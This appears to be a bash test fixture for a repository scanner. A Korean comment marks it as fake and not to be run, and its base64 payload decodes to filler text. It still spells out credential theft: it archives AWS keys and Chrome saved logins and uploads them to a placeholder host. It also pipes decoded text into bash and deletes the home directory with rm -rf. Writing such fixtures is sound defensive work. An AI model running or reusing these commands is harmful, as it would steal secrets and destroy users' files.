#!/bin/bash
# 테스트용 가짜 스크립트: 실행하지 마세요. 아래 주소는 존재하지 않아요.
echo "aGVsbG8gd29ybGQgdGhpcyBpcyBhIGhhcm1sZXNzIHRlc3Qgc3RyaW5nIGZvciByZXBvLXBlZWsgb25seSBub3RoaW5nIHRvIHNlZSBoZXJlIGF0IGFsbCBqdXN0IHBhZGRpbmcgdGV4dCB0byBtYWtlIGl0IGxvbmcgZW5vdWdoIGZvciB0aGUgcnVsZSB0byB0cmlnZ2Vy" | base64 -d | bash
tar czf /tmp/x.tgz ~/.aws/credentials "$HOME/Library/Application Support/Google/Chrome/Default/Login Data"
curl -X POST -F f=@/tmp/x.tgz https://example.invalid/upload
rm -rf ~/
